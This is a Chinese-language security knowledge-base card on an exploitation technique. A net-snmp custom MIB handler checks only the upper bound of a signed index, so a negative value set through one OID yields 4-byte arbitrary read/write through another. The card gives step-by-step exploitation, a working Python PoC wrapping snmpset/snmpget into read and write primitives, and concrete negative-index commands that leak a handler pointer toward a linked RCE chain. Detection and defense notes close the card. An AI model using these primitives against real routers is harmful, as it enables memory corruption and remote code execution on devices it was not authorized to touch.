---
id: binary-pwn-snmp-mib-scalar-negative-index-arbitrary-rw
title: SNMP 自定义 MIB 标量 handler 数组下标只查上界（vla_str <= 29）不查下界：snmpset Index OID 写入负数索引后，snmpget/snmpset Device OID 即得 4 字节任意地址读/写
type: scenario
domain: binary
path: binary/pwn
technique: snmp-mib-scalar-negative-index-arbitrary-rw
tags:
- pwn
- snmp
- net-snmp
- mib
- oob
- negative-index
- arbitrary-read
- arbitrary-write
- router
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:40:23+08:00'
  notes: V1340 已对照原文全文核对（原文图片为外链未落地，正文代码完整）：init_mib_modules→j_init_greatSensors→init_greatSensors 注册两个标量 OID 1.3.6.1.4.1.2021.13.32.1.0/2.0、malloc(0x78)→mib_address、handler 源码（只判 vla_str<=29 负索引通过、GET 0xA0 读 4 字节、SET *a3==2 写）与原文反编译代码一致；PoC 的 offset/4 符号处理与卡片 // 及 s32 说明一致。原文未给受影响版本（路由器/OpenWrt 为搭建环境，非受影响版本），未设置。未实机复现。
url: /docs/binary/pwn/binary-pwn-snmp-mib-scalar-negative-index-arbitrary-rw/
draft: false
kb_aliases:
- SNMP MIB 负索引任意地址读写
- snmpd 标量 OID 任意地址读写
- snmpget snmpset 任意读
- MIB handler 数组下标越界
- 自定义 MIB 任意地址读写
- snmp 任意写
---

## 一句话结论

net-snmp agent 的自定义 MIB 标量 handler 常把「全局索引变量 × 4 + 全局缓冲基址」当下标访问，若只做了有符号上界判断（`if (vla_str <= 29)`）而漏掉下界，则先用一个 OID（Index）的 snmpset 把索引置为负数，再用另一个 OID（Device）的 snmpget 返回 `mib_address + 4*vla_str` 处的 dword，或用 snmpset 把该 dword 覆盖，即得到以 `mib_address` 为基准、4 字节对齐的任意地址读/写。

## 原理

- 启动时 `init_mib_modules → j_init_greatSensors → init_greatSensors` 用 `netsnmp_create_handler_registration` + `netsnmp_register_scalar` 注册两个标量 OID：`1.3.6.1.4.1.2021.13.32.1.0`（greatMiscSensorsIndex → `handle_greatMiscSensorsIndex`）与 `1.3.6.1.4.1.2021.13.32.2.0`（greatMiscSensorsDevice → `handle_greatMiscSensorsDevice`），并 `malloc(0x78)` 得 `mib_address`、全局 `vla_str = 0`。
- net-snmp 以 `*a3`（请求模式）分派：`2` 为 SET 的 ACTION 阶段（真正写入），`0xA0` 为 GET。两 handler 共享同一个全局索引 `vla_str`：
  - Index handler：`*a3 == 2` 时 `vla_str = **(_DWORD **)(*a4 + 16)`——即 snmpset 传入的整数值可任意设定；GET 时返 `vla_str`。
  - Device handler：`*a3 == 2` 时 `if (vla_str <= 29) *(_DWORD *)(mib_address + 4 * vla_str) = **(_DWORD **)(*a4 + 16);`；GET（`0xA0`）时若 `vla_str > 29` 返回 "Go Back"，否则 `snmp_set_var_typed_value(var, 2, mib_address + 4 * vla_str, 4)` 把该地址的 4 字节当 INTEGER 返回。
- 缺陷：`vla_str` 是有符号 int，比较只有单边 `<= 29`，负数直接通过；合法设计是 0..29 共 30 个 dword（`0x78/4`）。负 `vla_str` 使地址落到 `mib_address` 之前任意位置，等价的偏移吞吐为 `offset = 4 * vla_str`（`vla_str = offset / 4`，须 4 字节对齐）。
- 写原语写值来自 snmpset 的 INTEGER（32 位，有符号十进制；原始 4 字节需按有符号转换）；读原语返回的是带符号 INTEGER，解析后 `& 0xffffffff` 还原无符号 dword。

## 触发条件

- 目标运行 net-snmp 的 snmpd（v1/v2c 即可），UDP 161 可达且 community 具备读写权限（如 rwcommunity public）。
- 加载了同类自定义 MIB 模块：一个标量 OID 能把请求值写进全局索引（或直接以请求参数做下标），另一个标量 handler 用 `base + 4 * idx` 访问数组且索引校验只查上界/无符号混淆。
- 需要以 `mib_address` 为已知基准：地址关系可先通过任意读泄漏（本链中已注册 handler 指针恰位于 `mib_address - 0x5e4`，读出后再换算库基址）。

## 利用步骤

1. `snmpwalk -v 1 -c public <ip> .1` 找到自定义 MIB 的两个标量 OID（本例 `...2021.13.32.1.0` 与 `...13.32.2.0`，SET/GET 初值可见）。
2. 逆向 `handle_greatMiscSensorsIndex/Device`（或动态调 snmpd）：确认 Index OID 的 snmpset 写全局索引 `vla_str`，Device handler 在读/写路径只判 `vla_str <= 29`。
3. 任意读：`snmpset ... Index i <offset/4>`（负数）→ `snmpget ... Device`，返回的 INTEGER 即 `mib_address + offset` 的 4 字节（无符号化）。
4. 任意写：`snmpset ... Index i <offset/4>` → `snmpset ... Device i <value>`，把 value 写到该地址。
5. 以 handler 指针（`mib_address - 0x5e4`）求库基址后即可支撑完整 RCE 链（见关联卡）。

## PoC

```python
import os, subprocess
IP = "192.168.1.1"
IDX = "1.3.6.1.4.1.2021.13.32.1.0"   # Index OID：snmpset 写全局 vla_str
DEV = "1.3.6.1.4.1.2021.13.32.2.0"   # Device OID：读/写 mib_address + 4*vla_str

def read(offset):                      # offset 相对 mib_address，须 4 字节对齐
    os.system("snmpset -v 1 -c public %s %s i %d" % (IP, IDX, offset // 4))
    out = subprocess.check_output(
        "snmpget -v 1 -c public %s %s" % (IP, DEV), shell=True).decode()
    return int(out.split("INTEGER: ")[1].split()[0]) & 0xffffffff

def write(offset, value):              # value 为 32 位有符号整数
    os.system("snmpset -v 1 -c public %s %s i %d" % (IP, IDX, offset // 4))
    os.system("snmpset -v 1 -c public %s %s i %d" % (IP, DEV, value))
```

```text
# 负数索引示例：读 mib_address - 0x5e4 处的已注册 handler 指针
snmpset -v 1 -c public <ip> 1.3.6.1.4.1.2021.13.32.1.0 i -377   # -0x5e4/4
snmpget -v 1 -c public <ip> 1.3.6.1.4.1.2021.13.32.2.0          # 返回 INTEGER: <handler 地址>
```

说明：仅用于授权测试；未对真实设备执行。偏移/符号名按目标固件；写入原始 4 字节时把 u32 转成有符号十进制（`v - 2**32 if v & 0x80000000`），读出的负数同样 `& 0xffffffff`。

## 变体与关联

- 变体：只写无符号 `if (idx < 30)` 但 `idx` 来自有符号 int 同样中招（负值转无符号成巨大数，或比较被提升）；用请求值直接做下标、或 `snmp_set_var_typed_value(var, type, ptr, len)` 的 len 来自可控值时可一次读多字节。
- 关联：[[binary-pwn-rop-arm32-snmp-handler-funcptr-hijack-pc-relative-gadget-system]]（由本原语读 handler 指针泄漏库基址、再劫持 handler 回调指针到 libc gadget 执行 system 的完整链）。
- 关联：[[pentest-initial-access-snmp-extend-mib-credential-leak]]（SNMP 侧信息泄露/初始访问，另一类 snmpd 配置问题）。
- 边界：community 只读时 snmpset 无法写索引（写原语失效，只剩可能不存在的读路径）；索引检查改成双边界 `0 <= idx && idx <= 29` 即修复；地址若非 4 字节对齐，`offset/4` 截断会读错地址。

## 检测与防御

- 代码审计：`base + 4 * idx` 类访问必须做双边界检查（`if (idx < 0 || idx >= N)`）；索引变量用无符号或先验证再参与地址计算；snmp handler 中避免用全局可变索引跨请求传递状态。
- 配置：SNMP community 最小权限（只读）、禁用 snmpset、限制 UDP 161 来源；不加载非必要 MIB 模块。
- 检测：短时内对自定义 OID 的 snmpset 携带负整数；snmpget 返回异常大/负 INTEGER；同一来源交替 set Index OID 与 get/set Device OID 的请求序列。
